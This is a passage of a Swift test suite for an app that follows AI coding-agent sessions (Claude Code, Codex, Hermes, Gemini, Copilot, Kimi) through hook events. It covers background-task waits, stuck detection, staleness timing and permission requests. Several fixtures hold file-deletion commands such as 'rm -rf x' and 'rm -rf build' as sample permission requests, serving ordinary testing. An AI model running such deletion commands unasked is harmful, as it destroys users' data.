        #expect(Attention.staleness(s, linger: linger, now: end.addingTimeInterval(245 * 60)) == 0)
    }

    @Test func thresholdsFollowTheSettings() {
        #expect(!Attention.flashes(waiting(), acknowledged: nil, now: t0.addingTimeInterval(50), after: 60))
        #expect(Attention.flashes(waiting(), acknowledged: nil, now: t0.addingTimeInterval(71), after: 60))
        var s = fold([claude("UserPromptSubmit", ["prompt": .string("go")]), claude("Stop", at: 1)])
        s.unreadSince = nil
        let end = s.lastEventAt
        func at(_ m: Double) -> Double { Attention.staleness(s, linger: 120 * 60, now: end.addingTimeInterval(m * 60), after: 30 * 60) }
        #expect(at(20) == 0)
        #expect(abs(at(75) - 1) < 1e-9)  // (30 + 120) / 2
        #expect(at(120) == 0)
        // Turning blue no earlier than the card leaves: never blue.
        #expect(Attention.staleness(s, linger: 30 * 60, now: end.addingTimeInterval(20 * 60), after: 30 * 60) == 0)
    }

    @Test func lookingAgainRestartsTheBlueClock() {
        var s = fold([claude("UserPromptSubmit", ["prompt": .string("go")]), claude("Stop", at: 1)])
        s.unreadSince = nil
        let end = s.lastEventAt, linger: TimeInterval = 8 * 3600
        #expect(Attention.staleness(s, linger: linger, now: end.addingTimeInterval(245 * 60)) > 0.99)
        // Opened again at the peak: back to plain, and the curve runs from then.
        s.reviewedAt = end.addingTimeInterval(245 * 60)
        #expect(s.quietSince == s.reviewedAt)
        #expect(Attention.staleness(s, linger: linger, now: end.addingTimeInterval(250 * 60)) == 0)
        #expect(abs(Attention.staleness(s, linger: linger, now: end.addingTimeInterval(490 * 60)) - 1) < 1e-9)
        // A look before the last event does not move it back.
        s.reviewedAt = end.addingTimeInterval(-60)
        #expect(s.quietSince == end)
    }

    @Test func retentionChoicesIncludeTwoAndThreeDays() {
        #expect(Attention.retentionChoices == [240, 480, 720, 1440, 2880, 4320])
        #expect(Attention.defaultRetentionMinutes == 1440)
        for choice in Attention.retentionChoices {
            #expect(Attention.snapRetention(choice) == choice)
        }
        #expect(Attention.snapRetention(2400) == 2880)
        #expect(Attention.snapRetention(3700) == 4320)
        #expect(Attention.snapRetention(10000) == 4320)

        var s = fold([claude("UserPromptSubmit", ["prompt": .string("go")]), claude("Stop", at: 1)])
        s.unreadSince = nil
        let end = s.lastEventAt
        for days in [2.0, 3.0] {
            let linger = days * 86400
            let peak = (Attention.staleAfter + linger) / 2
            #expect(abs(Attention.staleness(s, linger: linger, now: end.addingTimeInterval(peak)) - 1) < 1e-9)
            #expect(Attention.staleness(s, linger: linger, now: end.addingTimeInterval(linger)) == 0)
        }
    }
}

@Suite struct CodexBackground {
    private func codex(_ event: String, path: JSONValue?) -> HookEnvelope {
        var p: [String: JSONValue] = ["session_id": .string("01a15cf0-c3fc"), "hook_event_name": .string(event),
                                      "prompt": .string("app-generated request")]
        if let path { p["transcript_path"] = path }
        return HookEnvelope(agent: .codex, event: event, receivedAt: t0, payload: .object(p))
    }

    @Test func threadsWithoutRolloutAreIgnored() {
        #expect(Normalizer.normalize(codex("UserPromptSubmit", path: nil)).isEmpty)
        #expect(Normalizer.normalize(codex("SessionStart", path: .null)).isEmpty)
        #expect(Normalizer.normalize(codex("Stop", path: .string(""))).isEmpty)
        #expect(Normalizer.normalize(codex("UserPromptSubmit", path: .string("/r/rollout.jsonl"))).count == 1)
        // Claude Code is not affected.
        let claude = HookEnvelope(agent: .claudeCode, event: "UserPromptSubmit", receivedAt: t0,
                                  payload: .object(["session_id": .string("c"), "prompt": .string("hi")]))
        #expect(Normalizer.normalize(claude).count == 1)
    }
}

@Suite struct ClaudeBackgroundAgents {
    private func launch(_ id: String, at: TimeInterval) -> HookEnvelope {
        claude("PostToolUse", ["tool_name": .string("Agent"), "tool_use_id": .string("t-\(id)"),
                               "tool_response": .object(["isAsync": .bool(true), "agentId": .string(id)])], at: at)
    }

    private func notify(_ id: String, at: TimeInterval) -> HookEnvelope {
        claude("UserPromptSubmit", ["prompt": .string("<task-notification>\n<task-id>\(id)</task-id>\n<status>completed</status>\n</task-notification>")], at: at)
    }

    @Test func stopWaitsForTheLastBackgroundAgent() {
        let launched = fold([
            claude("UserPromptSubmit", ["prompt": .string("research both")]),
            launch("a1", at: 1),
            launch("a2", at: 2),
        ])
        #expect(launched.backgroundTasks == ["a1", "a2"])

        // The main agent says "waiting on them" and stops.
        let stopped = fold([claude("Stop", ["last_assistant_message": .string("Waiting.")], at: 3)], into: launched)
        #expect(stopped.status == .running)
        #expect(stopped.unreadSince == nil)
        #expect(stopped.turns.last?.endedAt == t0.addingTimeInterval(3))
        #expect(Alerts.between(launched, stopped) == nil)

        // The first one reports back; the main agent handles it and stops again.
        let first = fold([notify("a1", at: 10), claude("Stop", at: 12)], into: stopped)
        #expect(first.turns.count == 2)
        #expect(first.backgroundTasks == ["a2"])
        #expect(first.status == .running)
        #expect(Alerts.between(stopped, first) == nil)

        // The last one: now the turn is done.
        let beforeLast = fold([notify("a2", at: 20)], into: first)
        let done = fold([claude("Stop", ["last_assistant_message": .string("All in.")], at: 22)], into: beforeLast)
        #expect(done.backgroundTasks == nil)
        #expect(done.status == .idle)
        #expect(done.unreadSince == t0.addingTimeInterval(22))
        #expect(Alerts.between(beforeLast, done) == .done("All in."))
    }

    @Test func heldTurnIsNotFinishedByTheStuckCheck() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1), claude("Stop", at: 2)])
        let cfg = StuckConfig()
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(10), config: cfg, isAlive: { _ in true }) == nil)
        // A lost notification still surfaces, as silence, when no process can be asked.
        var unknown = s
        unknown.agentPid = nil
        #expect(StuckDetector.evaluate(unknown, now: t0.addingTimeInterval(400), config: cfg, isAlive: { _ in true })?.status == .stuck)
        // With the agent's process alive, a long wait (a training run) is not a stall.
        var live = s
        live.agentPid = 7
        #expect(StuckDetector.evaluate(live, now: t0.addingTimeInterval(20000), config: cfg, isAlive: { _ in true }) == nil)
        live.status = .stuck
        live.stuckReason = "No new events for 329 min"
        #expect(StuckDetector.evaluate(live, now: t0.addingTimeInterval(20000), config: cfg, isAlive: { _ in true })?.status == .running)
        // Its process gone, nothing is left to wait for.
        #expect(StuckDetector.evaluate(live, now: t0.addingTimeInterval(20000), config: cfg, isAlive: { _ in false })?.status == .idle)
        // Forgetting it (setting turned off) lets the check finish the session.
        var forgot = s
        forgot.backgroundTasks = nil
        #expect(StuckDetector.evaluate(forgot, now: t0.addingTimeInterval(10), config: cfg, isAlive: { _ in true })?.status == .idle)
    }

    @Test func idleNoticeKeepsTheHeldTurnsEnd() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1), claude("Stop", at: 2),
                      claude("Notification", ["notification_type": .string("idle_prompt")], at: 62)])
        #expect(s.status == .running)
        #expect(s.turns.last?.endedAt == t0.addingTimeInterval(2))
    }

    @Test func onlyTheMainAgentsAsyncLaunchesCount() {
        let sync = claude("PostToolUse", ["tool_name": .string("Agent"), "tool_use_id": .string("t"),
                                          "tool_response": .object(["agentId": .string("a0"), "content": .string("ok")])])
        let nested = claude("PostToolUse", ["agent_id": .string("a1"), "tool_name": .string("Agent"), "tool_use_id": .string("t2"),
                                            "tool_response": .object(["isAsync": .bool(true), "agentId": .string("a3")])])
        #expect(fold([claude("UserPromptSubmit", ["prompt": .string("x")]), sync, nested]).backgroundTasks == nil)
    }

    @Test func sessionEndForgetsThem() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1), claude("SessionEnd", at: 2)])
        #expect(s.backgroundTasks == nil)
        #expect(s.status == .ended)
    }

    @Test func resumedProcessForgetsTheOldOnesAgents() {
        let held = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1), claude("Stop", at: 2)])
        #expect(held.backgroundTasks == ["a1"])
        // `claude --resume` later: a new process, whose stop is not held for a1.
        var prompt = claude("UserPromptSubmit", ["prompt": .string("again")], at: 100)
        prompt.agentPid = 43
        var stop = claude("Stop", ["last_assistant_message": .string("Done.")], at: 108)
        stop.agentPid = 43
        let resumed = fold([prompt, stop], into: held)
        #expect(resumed.backgroundTasks == nil)
        #expect(resumed.status == .idle)
        // The same process keeps waiting.
        let same = fold([claude("UserPromptSubmit", ["prompt": .string("again")], at: 100), claude("Stop", at: 108)], into: held)
        #expect(same.backgroundTasks == ["a1"])
        #expect(same.status == .running)
    }

    @Test func exitedProcessFinishesAHeldSession() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1), claude("Stop", at: 2)])
        let out = StuckDetector.evaluate(s, now: t0.addingTimeInterval(10), config: StuckConfig(), isAlive: { _ in false })
        #expect(out?.status == .idle)
    }

    @Test func silenceAppliesWithAStartedBackgroundAgent() {
        var s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1),
                      claude("SubagentStart", ["agent_id": .string("a1")], at: 1), claude("Stop", at: 2)])
        s.agentPid = nil
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(400), config: StuckConfig(), isAlive: { _ in true })?.status == .stuck)
        // The agent's process still there to be told: the wait is not a stall.
        s.agentPid = 7
        #expect(StuckDetector.evaluate(s, now: t0.addingTimeInterval(400), config: StuckConfig(), isAlive: { _ in true }) == nil)
    }

    @Test func stopKeepsABackgroundAgentsPermission() {
        let input: JSONValue = .object(["command": .string("rm -rf x")])
        let s = fold([
            claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1),
            claude("PreToolUse", ["agent_id": .string("a1"), "tool_name": .string("Bash"), "tool_use_id": .string("b1"),
                                  "tool_input": input], at: 2),
            claude("PermissionRequest", ["agent_id": .string("a1"), "tool_name": .string("Bash"), "tool_input": input,
                                         Normalizer.awaitingKey: .bool(true)], at: 3),
            claude("Stop", at: 4),
        ])
        #expect(s.status == .needsInput)
        #expect(s.pendingPermission?.awaitingDecision == true)
    }

    @Test func resumedAgentIsWaitedForAgain() {
        let resume = claude("PostToolUse", ["tool_name": .string("SendMessage"), "tool_use_id": .string("m"),
                                            "tool_response": .object(["success": .bool(true), "resumedAgentId": .string("a1")])], at: 30)
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1), notify("a1", at: 20), resume,
                      claude("Stop", at: 31)])
        #expect(s.backgroundTasks == ["a1"])
        #expect(s.status == .running)
    }

    @Test func notificationNamesEveryFinishedTask() {
        let p = "<task-notification>\n<task-id>a1</task-id>\n<status>completed</status>\n</task-notification>\n<task-notification>\n<task-id>b2</task-id>\n<status>failed</status>\n</task-notification>"
        #expect(Normalizer.notifiedTasks(p) == ["a1", "b2"])
        #expect(Normalizer.notifiedTasks("see <task-id>a1</task-id>").isEmpty)
        // A Monitor's event: the watch is still running.
        #expect(Normalizer.notifiedTasks("<task-notification>\n<task-id>m1</task-id>\n<summary>Monitor event: \"x\"</summary>\n<event>epoch 3</event>\n</task-notification>").isEmpty)
    }

    @Test func stopWaitsForAMonitorUntilItsStreamEnds() {
        let watch = claude("PostToolUse", ["tool_name": .string("Monitor"), "tool_use_id": .string("t-m1"),
                                           "tool_input": .object(["command": .string("tail -f log"), "description": .string("training")]),
                                           "tool_response": .object(["persistent": .bool(false), "taskId": .string("m1"),
                                                                     "timeoutMs": .number(1_800_000)])], at: 1)
        let event = claude("UserPromptSubmit", ["prompt": .string("<task-notification>\n<task-id>m1</task-id>\n<summary>Monitor event: \"training\"</summary>\n<event>epoch 3</event>\n</task-notification>")], at: 40)
        let waiting = fold([claude("UserPromptSubmit", ["prompt": .string("train it")]), watch,
                            claude("Stop", at: 2), event, claude("Stop", at: 45)])
        #expect(waiting.backgroundTasks == ["m1"])
        #expect(waiting.status == .running)

        let done = fold([notify("m1", at: 90), claude("Stop", at: 95)], into: waiting)
        #expect(done.backgroundTasks == nil)
        #expect(done.status == .idle)
    }

    @Test func stopListDropsTasksClaudeNoLongerRuns() {
        func stop(_ ids: [String]?, at: TimeInterval) -> HookEnvelope {
            claude("Stop", ids.map { ["background_tasks": .array($0.map { .object(["id": .string($0), "type": .string("subagent")]) })] } ?? [:], at: at)
        }
        let out = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1), launch("a2", at: 2)])
        // An older Claude without the list changes nothing.
        let old = fold([stop(nil, at: 3)], into: out)
        #expect(old.backgroundTasks == ["a1", "a2"] && old.status == .running)
        // a2's notice was missed: Claude no longer lists it. Once could be a notice still on its
        // way, so it is only marked; unlisted again, it is dropped.
        let one = fold([stop(["a1", "b9"], at: 3)], into: out)
        #expect(one.backgroundTasks == ["a1", "a2"] && one.unlistedTasks == ["a2"] && one.status == .running)
        let twice = fold([notify("a1", at: 4), stop(["b9"], at: 6)], into: one)
        #expect(twice.backgroundTasks == nil && twice.unlistedTasks == nil && twice.status == .idle)
        // The notice that was on its way clears the mark.
        let came = fold([notify("a2", at: 4)], into: one)
        #expect(came.backgroundTasks == ["a1"] && came.unlistedTasks == nil)
        // Left unlisted, the app drops it after a quiet while: the held turn is then done.
        let none = fold([stop([], at: 3)], into: out)
        #expect(none.unlistedTasks == ["a1", "a2"] && none.status == .running)
        var quiet = none
        for id in ["a1", "a2"] {
            quiet = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: quiet.lastEventAt, kind: .backgroundEnd(id: id)), to: quiet)
        }
        #expect(quiet.backgroundTasks == nil && quiet.status == .idle && quiet.turns.last?.endedAt == t0.addingTimeInterval(3))
    }

    /// A Stop spooled from the turn before must not drop a task the next turn launched.
    @Test func lateStopListLeavesTheNextTurnsTasks() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("a")], at: 1),
                      claude("UserPromptSubmit", ["prompt": .string("b")], at: 5), launch("y", at: 6),
                      claude("Stop", ["background_tasks": .array([])], at: 4),
                      claude("Stop", ["background_tasks": .array([.object(["id": .string("y")])])], at: 10)])
        #expect(s.backgroundTasks == ["y"] && s.unlistedTasks == nil && s.status == .running)
    }

    /// A failed TaskStop for a task already gone still ends the wait for it.
    @Test func stoppingAGoneTaskEndsIt() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("m1", at: 1),
                      claude("PostToolUseFailure", ["tool_name": .string("TaskStop"), "tool_use_id": .string("t2"),
                                                    "tool_input": .object(["task_id": .string("m1")]),
                                                    "error": .string("No task found with ID: m1")], at: 2)])
        #expect(s.backgroundTasks == nil)
    }

    /// A turn held for tasks the transcript later shows over (a stored session whose Monitor expiry
    /// an older build missed) is done where it ended, without a new notice.
    @Test func endsFromTheTranscriptSettleAHeldTurn() {
        let held = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("m1", at: 1), launch("m2", at: 2),
                         claude("Stop", at: 10)])
        #expect(held.status == .running && held.turns.last?.endedAt != nil)
        var s = held
        for id in ["m1", "m2"] {
            s = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: s.lastEventAt, kind: .backgroundEnd(id: id)), to: s)
        }
        #expect(s.status == .idle && s.backgroundTasks == nil)
        #expect(s.turns.last?.endedAt == t0.addingTimeInterval(10))
    }

    /// Mid-turn, the last task's end leaves the running turn alone.
    @Test func lastTaskEndingMidTurnKeepsTheTurn() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1), notify("a1", at: 5)])
        #expect(s.status == .running && s.turns.last?.endedAt == nil)
    }

    @Test func revivedAgentIsWaitedFor() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]),
                      claude("PostToolUse", ["tool_name": .string("SendMessage"), "tool_use_id": .string("t1"),
                                             "tool_response": .object(["success": .bool(true), "revivedAgentId": .string("a7")])], at: 1)])
        #expect(s.backgroundTasks == ["a7"])
    }

    @Test func reportsMidTurnJoinTheTurn() {
        let running = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), launch("a1", at: 1)])
        let s = fold([notify("a1", at: 5),
                      claude("UserPromptSubmit", ["prompt": .string("<cross-session-message from=\"uds:/tmp/x.sock\">\nhi\n</cross-session-message>")], at: 6),
                      claude("UserPromptSubmit", ["prompt": .string("[Cross-session idle notice] \"other\" is idle now")], at: 7)],
                     into: running)
        #expect(s.turns.count == 1 && s.turns[0].endedAt == nil && s.turns[0].interrupted == nil)
        #expect(s.backgroundTasks == nil && s.status == .running)
        // Between turns a report starts one.
        let next = fold([claude("Stop", at: 8), notify("a9", at: 20)], into: s)
        #expect(next.turns.count == 2 && next.turns[0].interrupted == nil && next.status == .running)
    }

    @Test func lateStopLeavesTheNextTurn() {
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("a")], at: 1),
                      claude("UserPromptSubmit", ["prompt": .string("b")], at: 5),
                      claude("Stop", at: 4)])
        #expect(s.turns.count == 2 && s.turns[1].endedAt == nil && s.status == .running)
        // Its Stop spooled, turn a was still open when a report came: the report joined it, and
        // the late Stop is from before that.
        let joined = fold([claude("UserPromptSubmit", ["prompt": .string("a")], at: 1), notify("z", at: 5), claude("Stop", at: 4)])
        #expect(joined.turns.count == 1 && joined.turns[0].endedAt == nil && joined.status == .running)
    }

    /// Esc, then a report Claude starts a turn for, then the marker is read: the report's turn
    /// goes on rather than the session reading idle.
    @Test func markerBeforeAJoinedReportSplitsTheTurn() {
        let open = fold([claude("UserPromptSubmit", ["prompt": .string("a")], at: 1), notify("x", at: 12)])
        #expect(open.turns.count == 1)
        let s = SessionReducer.apply(AgentEvent(agent: .claudeCode, sessionId: "s1", at: t0.addingTimeInterval(14),
                                                kind: .interruptSeen(at: t0.addingTimeInterval(10))), to: open)
        #expect(s.turns.count == 2 && s.turns[0].interrupted == true && s.turns[0].endedAt == t0.addingTimeInterval(10))
        #expect(s.turns[1].startedAt == t0.addingTimeInterval(12) && s.turns[1].interrupted == nil
                && s.turns[1].prompt.hasPrefix("<task-notification>"))
        #expect(s.status == .running)
        let done = fold([claude("Stop", at: 20)], into: s)
        #expect(done.status == .idle && Alerts.between(s, done)?.isDone == true)
    }

    /// A permission request replayed after its call already ran asks nothing.
    @Test func latePermissionRequestIsIgnored() {
        let input: JSONValue = .object(["command": .string("rm x")])
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("a")]),
                      claude("PreToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"), "tool_input": input], at: 1),
                      claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("u1"), "tool_input": input], at: 3),
                      claude("PermissionRequest", ["tool_name": .string("Bash"), "tool_input": input], at: 1.5)])
        #expect(s.status == .running && s.pendingPermission == nil)
    }

    @Test func stopNoLongerWaitsForAMonitorThatExpired() {
        let watch = claude("PostToolUse", ["tool_name": .string("Monitor"), "tool_use_id": .string("t-m1"),
                                           "tool_input": .object(["command": .string("tail -f log"), "description": .string("training")]),
                                           "tool_response": .object(["persistent": .bool(false), "taskId": .string("m1"),
                                                                     "timeoutMs": .number(1_800_000)])], at: 1)
        let expired = claude("UserPromptSubmit", ["prompt": .string("<task-notification>\n<task-id>m1</task-id>\n<summary>Monitor event: \"training\"</summary>\n<event>[Monitor expired after 30m with 3 events delivered. Re-arm it if you still need the watch.]</event>\n</task-notification>")], at: 1801)
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("train it")]), watch,
                      claude("Stop", at: 2), expired, claude("Stop", at: 1810)])
        #expect(s.backgroundTasks == nil)
        #expect(s.status == .idle)
    }

    private func shell(_ id: String, at: TimeInterval, _ extra: [String: JSONValue] = [:], agent: String? = nil) -> HookEnvelope {
        var resp: [String: JSONValue] = ["stdout": .string(""), "stderr": .string(""), "interrupted": .bool(false),
                                         "backgroundTaskId": .string(id)]
        resp.merge(extra) { $1 }
        var f: [String: JSONValue] = ["tool_name": .string("Bash"), "tool_use_id": .string("t-\(id)"),
                                      "tool_input": .object(["command": .string("make test"), "run_in_background": .bool(true)]),
                                      "tool_response": .object(resp)]
        f["agent_id"] = agent.map(JSONValue.string)
        return claude("PostToolUse", f, at: at)
    }

    @Test func stopWaitsForABackgroundShell() {
        let stopped = fold([claude("UserPromptSubmit", ["prompt": .string("run the tests")]), shell("b7", at: 1),
                            claude("Stop", ["last_assistant_message": .string("Waiting for the tests.")], at: 2)])
        #expect(stopped.backgroundTasks == ["b7"])
        #expect(stopped.status == .running)
        #expect(stopped.unreadSince == nil)

        let beforeDone = fold([notify("b7", at: 60)], into: stopped)
        let done = fold([claude("Stop", ["last_assistant_message": .string("Tests pass.")], at: 62)], into: beforeDone)
        #expect(done.status == .idle)
        #expect(Alerts.between(beforeDone, done) == .done("Tests pass."))
    }

    @Test func shellsThatCannotNotifyAreNotWaitedFor() {
        // Killed with the final response; a sub-agent's shell reports to the sub-agent.
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]),
                      shell("b1", at: 1, ["backgroundEndsWithFinalResponse": .bool(true)]),
                      shell("b2", at: 1, agent: "a1"),
                      claude("PostToolUse", ["tool_name": .string("Bash"), "tool_use_id": .string("t"),
                                             "tool_response": .object(["stdout": .string("ok"), "interrupted": .bool(false)])], at: 1),
                      claude("Stop", at: 2)])
        #expect(s.backgroundTasks == nil)
        #expect(s.status == .idle)
    }

    @Test func stoppedShellIsNotWaitedFor() {
        let stop = claude("PostToolUse", ["tool_name": .string("TaskStop"), "tool_use_id": .string("k"),
                                          "tool_input": .object(["task_id": .string("b7")]),
                                          "tool_response": .object(["message": .string("Stopped"), "task_id": .string("b7")])], at: 5)
        let s = fold([claude("UserPromptSubmit", ["prompt": .string("x")]), shell("b7", at: 1), stop, claude("Stop", at: 6)])
        #expect(s.backgroundTasks == nil)
        #expect(s.status == .idle)
    }
}

@Suite struct HermesFlow {
    private func hermes(_ event: String, _ extra: [String: JSONValue] = [:], tool: String? = nil,
                        input: JSONValue = .null, at: TimeInterval = 0) -> HookEnvelope {
        var p: [String: JSONValue] = ["hook_event_name": .string(event), "session_id": .string("h1"),
                                      "cwd": .string("/tmp/proj"), "tool_input": input, "extra": .object(extra)]
        p["tool_name"] = tool.map(JSONValue.string) ?? .null
        return HookEnvelope(agent: .hermes, event: event, receivedAt: t0.addingTimeInterval(at), payload: .object(p))
    }

    @Test func turnWithToolAndInterrupt() {
        let s = fold([
            hermes("pre_llm_call", ["user_message": .string("list files"), "is_first_turn": .bool(true)]),
            hermes("pre_tool_call", ["tool_call_id": .string("c1")], tool: "terminal",
                   input: .object(["command": .string("ls")]), at: 1),
            hermes("post_tool_call", ["tool_call_id": .string("c1"), "status": .string("ok"), "result": .string("a b")],
                   tool: "terminal", input: .object(["command": .string("ls")]), at: 2),
            hermes("post_llm_call", ["assistant_response": .string("Two files.")], at: 3),
            hermes("on_session_end", ["completed": .bool(true)], at: 4),
        ])
        #expect(s.title == "list files")
        #expect(s.latestTool?.isRunning == false)
        #expect(s.status == .idle)
        #expect(s.lastReply == "Two files.")
        #expect(s.resumeCommand == "hermes --resume 'h1'" || s.resumeCommand == "hermes --resume h1")

        let ended = fold([hermes("on_session_finalize", at: 5)], into: s)
        #expect(ended.status == .ended)
    }

    @Test func failedToolAndEmptySession() {
        let evs = Normalizer.normalize(hermes("post_tool_call", ["status": .string("error"), "error_message": .string("boom")],
                                              tool: "terminal", input: .object(["command": .string("x")])))
        guard case .toolEnd(_, _, let out, let isError, _) = evs.first?.kind else { Issue.record("no toolEnd"); return }
        #expect(isError && out == "boom")
        var e = hermes("pre_llm_call")
        if case .object(var o) = e.payload { o["session_id"] = .string(""); e.payload = .object(o) }
        #expect(Normalizer.normalize(e).isEmpty)
    }
}

/// Gemini CLI and Copilot CLI are renamed into the Claude schema.
@Suite struct RenamedSchemas {
    private func env(_ agent: AgentKind, _ event: String, _ p: [String: JSONValue], at: TimeInterval = 0) -> HookEnvelope {
        HookEnvelope(agent: agent, event: event, receivedAt: t0.addingTimeInterval(at), payload: .object(p))
    }
    private func gemini(_ event: String, _ fields: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
        var p: [String: JSONValue] = ["session_id": .string("g1"), "cwd": .string("/tmp/proj"), "hook_event_name": .string(event)]
        p.merge(fields) { $1 }
        return env(.gemini, event, p, at: at)
    }
    private func copilot(_ event: String, _ fields: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
        var p: [String: JSONValue] = ["sessionId": .string("c1"), "cwd": .string("/tmp/proj"), "timestamp": .number(1)]
        p.merge(fields) { $1 }
        return env(.copilot, event, p, at: at)
    }

    @Test func geminiTurn() {
        let input: JSONValue = .object(["command": .string("ls")])
        let s = fold([
            gemini("SessionStart", ["source": .string("startup")]),
            gemini("BeforeAgent", ["prompt": .string("list files")], at: 1),
            gemini("BeforeTool", ["tool_name": .string("run_shell_command"), "tool_input": input], at: 2),
            gemini("AfterTool", ["tool_name": .string("run_shell_command"), "tool_input": input,
                                 "tool_response": .object(["llmContent": .string("a b"), "returnDisplay": .string("a b")])], at: 3),
            gemini("AfterAgent", ["prompt": .string("list files"), "prompt_response": .string("Two files.")], at: 4),
        ])
        #expect(s.title == "list files")
        #expect(s.latestTool?.isRunning == false && s.latestTool?.output == "a b" && s.latestTool?.isError == false)
        #expect(s.status == .idle && s.lastReply == "Two files.")

        let failed = fold([
            gemini("BeforeTool", ["tool_name": .string("read_file"), "tool_input": input]),
            gemini("AfterTool", ["tool_name": .string("read_file"), "tool_input": input,
                                 "tool_response": .object(["llmContent": .object(["text": .string("x")]),
                                                           "error": .object(["message": .string("no such file")])])], at: 1),
        ])
        #expect(failed.latestTool?.isError == true && failed.latestTool?.isRunning == false)

        let asked = fold([gemini("Notification", ["notification_type": .string("ToolPermission"),
                                                  "message": .string("Allow run_shell_command?")], at: 5)], into: s)
        #expect(asked.status == .needsInput)
    }

    @Test func copilotTurnAndPermission() {
        let args: JSONValue = .string(#"{"command":"rm -rf build"}"#)
        let s = fold([
            copilot("sessionStart", ["source": .string("new")]),
            copilot("userPromptSubmitted", ["prompt": .string("clean up")], at: 1),
            copilot("preToolUse", ["toolName": .string("bash"), "toolArgs": args], at: 2),
            copilot("permissionRequest", ["toolName": .string("bash"), "toolArgs": args, Normalizer.awaitingKey: .bool(true)], at: 3),
        ])
        #expect(s.title == "clean up")
        #expect(s.status == .needsInput && s.pendingPermission?.awaitingDecision == true)
        #expect(s.needsInputMessage == "bash: rm -rf build")

        let done = fold([
            copilot("postToolUse", ["toolName": .string("bash"), "toolArgs": args,
                                    "toolResult": .object(["resultType": .string("success"), "textResultForLlm": .string("ok")])], at: 4),
            copilot("agentStop", ["transcriptPath": .string("/tmp/t.jsonl"), "stopReason": .string("end_turn")], at: 5),
        ], into: s)
        #expect(done.pendingPermission == nil)
        #expect(done.latestTool?.isRunning == false && done.latestTool?.output == "ok")
        #expect(done.status == .idle)

        let failed = fold([
            copilot("preToolUse", ["toolName": .string("bash"), "toolArgs": args]),
            copilot("postToolUse", ["toolName": .string("bash"), "toolArgs": args,
                                    "toolResult": .object(["resultType": .string("failure"), "textResultForLlm": .string("boom")])], at: 1),
        ])
        #expect(failed.latestTool?.isError == true && failed.latestTool?.output == "boom")
        #expect(Normalizer.normalize(copilot("sessionEnd", ["sessionId": .null])).isEmpty)
    }

    private func kimi(_ event: String, _ fields: [String: JSONValue] = [:], at: TimeInterval = 0) -> HookEnvelope {
        var p: [String: JSONValue] = ["session_id": .string("k1"), "cwd": .string("/tmp/proj"), "hook_event_name": .string(event)]
        p.merge(fields) { $1 }
        return env(.kimi, event, p, at: at)
    }

    @Test func kimiTurnAndPermission() {
        let input: JSONValue = .object(["command": .string("rm -rf build")])
        let tool: [String: JSONValue] = ["tool_name": .string("Shell"), "tool_input": input, "tool_call_id": .string("call_1")]
        let s = fold([
            kimi("SessionStart", ["source": .string("startup")]),
            kimi("UserPromptSubmit", ["prompt": .string("clean up")], at: 1),
            kimi("PreToolUse", tool, at: 2),
            // Notify-only: never shown as waiting on the app, even if a stray awaiting key arrives.
            kimi("PermissionRequest", tool.merging(["action": .string("run"), Normalizer.awaitingKey: .bool(true)]) { $1 }, at: 3),
        ])
        #expect(s.title == "clean up")
        #expect(s.status == .needsInput && s.pendingPermission?.id == "call_1" && s.pendingPermission?.awaitingDecision == false)

        let answered = fold([kimi("PermissionResult", ["tool_call_id": .string("call_1"), "decision": .string("approved")], at: 4)], into: s)
        #expect(answered.status == .running && answered.pendingPermission == nil)

        let done = fold([
            kimi("PostToolUse", tool.merging(["tool_output": .string("removed")]) { $1 }, at: 5),
            kimi("Stop", ["stop_hook_active": .bool(false)], at: 6),
        ], into: answered)
        #expect(done.latestTool?.isRunning == false && done.latestTool?.output == "removed")
        #expect(done.status == .idle)

        let failed = fold([
            kimi("PreToolUse", tool),
            kimi("PostToolUseFailure", tool.merging(["error": .object(["message": .string("denied")])]) { $1 }, at: 1),
            kimi("Interrupt", at: 2),
        ])
        #expect(failed.latestTool?.isError == true && failed.latestTool?.output == "denied")
        #expect(failed.status == .idle && failed.turns.last?.interrupted == true)
    }

    @Test func kimiPromptPartsAndSubagent() {
        let parts: JSONValue = .array([.object(["type": .string("text"), "text": .string("fix")]),
                                       .object(["type": .string("image_url"), "image_url": .string("x")]),
                                       .object(["type": .string("text"), "text": .string("the build")])])
        let agent: [String: JSONValue] = ["tool_name": .string("Agent"), "tool_input": .object([:]), "tool_call_id": .string("a1")]
        let sub: [String: JSONValue] = ["tool_name": .string("Shell"), "tool_input": .object([:]), "tool_call_id": .string("s1")]
        let s = fold([
            kimi("UserPromptSubmit", ["prompt": parts]),
            kimi("PreToolUse", agent, at: 1),
            kimi("SubagentStart", ["agent_name": .string("coder")], at: 2),
            kimi("PreToolUse", sub, at: 3),
            kimi("PostToolUse", sub, at: 4),
            // The sub-agent's own Stop: the parent turn goes on.
            kimi("Stop", at: 5),
        ])
        #expect(s.title == "fix the build")
